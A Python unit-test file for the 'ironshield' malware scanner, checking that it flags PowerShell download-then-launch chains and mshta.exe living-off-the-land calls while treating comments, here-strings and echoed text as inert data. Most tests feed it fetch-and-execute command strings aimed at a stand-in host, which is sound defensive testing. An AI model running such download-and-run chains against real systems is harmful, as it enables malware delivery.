"""Matched static examples; these strings are scanned, never executed."""
import unittest
from unittest.mock import patch

from ironshield.scanner import MalwareRiskScanner, ScannerConfig
from ironshield.script_analysis import inspect_script
from ironshield.static_rules import analyze_static_rules

DOWNLOAD = "Invoke-WebRequest https://example.invalid/inert.ps1 -OutFile inert.ps1"
LAUNCH = "& ./inert.ps1"


class ScriptAnalysisTests(unittest.TestCase):
    def codes(self, text, name="test.ps1"):
        data = text.encode("utf-8") if isinstance(text, str) else text
        return {r.code for r in analyze_static_rules(data, name).reasons}

    def test_download_then_launch(self):
        self.assertIn("embedded_script", self.codes(DOWNLOAD + "\n" + LAUNCH))

    def test_same_line_sequence(self):
        self.assertIn("embedded_script", self.codes(DOWNLOAD + "; " + LAUNCH))

    def test_path_normalization(self):
        self.assertIn("embedded_script", self.codes(DOWNLOAD + '\n& ".\\INERT.ps1"'))

    def test_quoted_path_with_spaces(self):
        text = 'Invoke-WebRequest -Uri "https://example.invalid/inert" -UseBasicParsing -OutFile "my file.ps1"\n& ".\\my file.ps1"'
        self.assertIn("embedded_script", self.codes(text))

    def test_download_only(self):
        self.assertNotIn("embedded_script", self.codes(DOWNLOAD))

    def test_unrelated_launch(self):
        self.assertNotIn("embedded_script", self.codes(DOWNLOAD + "\n& ./different.ps1"))

    def test_reverse_order(self):
        self.assertNotIn("embedded_script", self.codes(LAUNCH + "\n" + DOWNLOAD))

    def test_bare_string_not_invocation(self):
        self.assertNotIn("embedded_script", self.codes(DOWNLOAD + '\n"./inert.ps1"'))

    def test_invalid_duplicate_and_unknown_arguments(self):
        for tail in (' -OutFile other.ps1', ' -Unknown value', ' -Headers https://example.invalid'):
            self.assertFalse(inspect_script((DOWNLOAD + tail + '\n' + LAUNCH).encode(), '.ps1').download_launch)

    def test_url_in_other_argument_is_not_download_source(self):
        text = 'Invoke-WebRequest local -UserAgent https://example.invalid -OutFile inert.ps1\n' + LAUNCH
        self.assertFalse(inspect_script(text.encode(), '.ps1').download_launch)

    def test_path_change_or_overwrite_breaks_flow(self):
        for command in ('Set-Location elsewhere', 'Set-Content inert.ps1 harmless', '$x = Get-Item inert.ps1', 'if ($false) {', '}'):
            with self.subTest(command=command):
                self.assertFalse(inspect_script((DOWNLOAD + '\n' + command + '\n' + LAUNCH).encode(), '.ps1').download_launch)

    def test_comments_do_not_create_evidence(self):
        text = '# ' + DOWNLOAD + '\n' + LAUNCH + '\n<#\nmshta.exe https://example.invalid/inert\n#>'
        self.assertNotIn("embedded_script", self.codes(text))
        self.assertNotIn("living_off_land_chain", self.codes(text))

    def test_comments_between_commands(self):
        self.assertIn("embedded_script", self.codes(DOWNLOAD + ' # saved file\n# a note\n' + LAUNCH))

    def test_here_strings_are_data(self):
        for quote in ("'", '"'):
            text = '$example = @' + quote + '\n' + DOWNLOAD + '\n' + LAUNCH + '\nmshta.exe https://example.invalid/inert\n' + quote + '@'
            self.assertNotIn("embedded_script", self.codes(text))
            self.assertNotIn("living_off_land_chain", self.codes(text))

    def test_unterminated_here_string_reports_gap(self):
        self.assertIn("script_analysis_limit", self.codes("$text = @'\nexample"))

    def test_here_string_body_with_quotes_and_comments_remains_data(self):
        text = '$text = @\'\n"quoted" # comment\nmshta.exe https://example.invalid/inert\n\'@\nWrite-Host done'
        self.assertNotIn("living_off_land_chain", self.codes(text))

    def test_multiline_quoted_string_is_data(self):
        text = '$text = "\nmshta.exe https://example.invalid/inert\n"'
        self.assertNotIn("living_off_land_chain", self.codes(text))
        self.assertNotIn("embedded_script", self.codes(text))

    def test_unterminated_string_or_comment_reports_gap(self):
        for text in ('"unfinished\nmshta.exe https://example.invalid/inert', '<# unfinished comment'):
            self.assertIn("script_analysis_limit", self.codes(text))
            self.assertNotIn("living_off_land_chain", self.codes(text))

    def test_commands_after_here_string_still_inspected(self):
        text = "$text = @'\nexample\n'@\nmshta.exe https://example.invalid/inert"
        self.assertIn("living_off_land_chain", self.codes(text))

    def test_utf16_script(self):
        self.assertIn("embedded_script", self.codes((DOWNLOAD + '\n' + LAUNCH).encode('utf-16')))

    def test_batch_literal_variable(self):
        self.assertIn("living_off_land_chain", self.codes('set "helper=mshta.exe"\n%helper% https://example.invalid/inert', 'test.cmd'))

    def test_batch_case_insensitive_variable(self):
        self.assertIn("living_off_land_chain", self.codes('@SET helper=mshta.exe\n%HELPER% https://example.invalid/inert', 'test.bat'))

    def test_batch_quoted_executable_path(self):
        self.assertIn("living_off_land_chain", self.codes('set "helper=C:\\Windows\\System32\\mshta.exe"\n"%helper%" https://example.invalid/inert', 'test.cmd'))

    def test_reassigned_batch_variable(self):
        text = 'set "helper=mshta.exe"\nset "helper=echo"\n%helper% https://example.invalid/inert'
        self.assertNotIn("living_off_land_chain", self.codes(text, 'test.cmd'))

    def test_unknown_batch_value_invalidates_previous(self):
        for value in ('%unknown%', '!unknown!', ''):
            text = 'set "helper=mshta.exe"\nset "helper=' + value + '"\n%helper% https://example.invalid/inert'
            self.assertNotIn("living_off_land_chain", self.codes(text, 'test.cmd'))

    def test_batch_no_host_environment_lookup(self):
        with patch.dict('os.environ', {'helper': 'mshta.exe'}):
            self.assertNotIn("living_off_land_chain", self.codes('%helper% https://example.invalid/inert', 'test.cmd'))

    def test_batch_scope_barriers(self):
        for barrier in ('endlocal', 'setlocal', 'goto label', ':label', 'call other.cmd', 'if 1==2 echo ignored'):
            text = 'set "helper=mshta.exe"\n' + barrier + '\n%helper% https://example.invalid/inert'
            self.assertNotIn("living_off_land_chain", self.codes(text, 'test.cmd'))

    def test_batch_comments_are_not_assignments_or_commands(self):
        text = 'rem set "helper=mshta.exe"\n%helper% https://example.invalid/inert\n:: mshta.exe https://example.invalid/inert'
        self.assertNotIn("living_off_land_chain", self.codes(text, 'test.cmd'))

    def test_batch_compound_line_does_not_assume_late_expansion(self):
        text = 'set "helper=mshta.exe" & %helper% https://example.invalid/inert'
        self.assertNotIn("living_off_land_chain", self.codes(text, 'test.cmd'))

    def test_batch_block_does_not_assume_per_line_expansion(self):
        text = 'if 1==1 (\nset "helper=mshta.exe"\n%helper% https://example.invalid/inert\n)'
        self.assertNotIn("living_off_land_chain", self.codes(text, 'test.cmd'))

    def test_batch_direct_command_after_separator_still_detected(self):
        text = 'echo hello & mshta.exe https://example.invalid/inert'
        self.assertIn("living_off_land_chain", self.codes(text, 'test.cmd'))

    def test_training_prose_is_not_command_position(self):
        self.assertNotIn("living_off_land_chain", self.codes('Training example only: "mshta.exe https://example.invalid/lesson". Do not run this.', 'training.txt'))

    def test_literal_and_echoed_commands_are_data(self):
        for text in ('"mshta.exe https://example.invalid/inert"', 'echo "mshta.exe https://example.invalid/inert"', 'Write-Output "mshta.exe https://example.invalid/inert"'):
            self.assertNotIn("living_off_land_chain", self.codes(text))

    def test_explicit_shell_wrappers_still_warn(self):
        for text in ('cmd.exe /c mshta.exe https://example.invalid/inert', 'powershell -Command "mshta.exe https://example.invalid/inert"', '& "C:\\Windows\\System32\\mshta.exe" https://example.invalid/inert'):
            self.assertIn("living_off_land_chain", self.codes(text))

    def test_text_files_do_not_get_variable_or_flow_inference(self):
        self.assertNotIn("embedded_script", self.codes(DOWNLOAD + '\n' + LAUNCH, 'example.txt'))
        self.assertNotIn("living_off_land_chain", self.codes('set "helper=mshta.exe"\n%helper% https://example.invalid/inert', 'example.txt'))

    def test_undecodable_script_is_partial_without_risk_points(self):
        scanner = MalwareRiskScanner(ScannerConfig(use_signature_check=False, cache_enabled=False))
        finding = scanner.scan_bytes(b'\xffnot utf8', 'text.ps1', 'text.ps1')
        self.assertEqual(finding.inspection_status, 'partial')
        self.assertEqual(next(r.score for r in finding.reasons if r.code == 'script_analysis_limit'), 0)

    def test_size_and_command_limits_report_gap(self):
        for setting, value, text in [('MAX_CHARS', 10, 'Write-Host hello\n' * 3), ('MAX_COMMANDS', 2, 'echo hello\n' * 3), ('MAX_COMMAND_CHARS', 10, 'echo ' + 'a' * 20), ('MAX_VARIABLES', 1, 'set a=one\nset b=two')]:
            with self.subTest(setting=setting), patch('ironshield.script_analysis.' + setting, value):
                self.assertIn('script_analysis_limit', self.codes(text, 'test.cmd'))

    def test_flow_distance_is_bounded(self):
        text = DOWNLOAD + '\n' + '# note\n' * 33 + LAUNCH
        self.assertFalse(inspect_script(text.encode(), '.ps1').download_launch)

    def test_flow_adds_one_reason_and_does_not_include_url(self):
        result = analyze_static_rules((DOWNLOAD + '\nStart-Process ./inert.ps1').encode(), 'test.ps1')
        reasons = [r for r in result.reasons if r.code == 'embedded_script']
        self.assertEqual(len(reasons), 1)
        self.assertNotIn('example.invalid', reasons[0].detail)


if __name__ == '__main__':
    unittest.main()
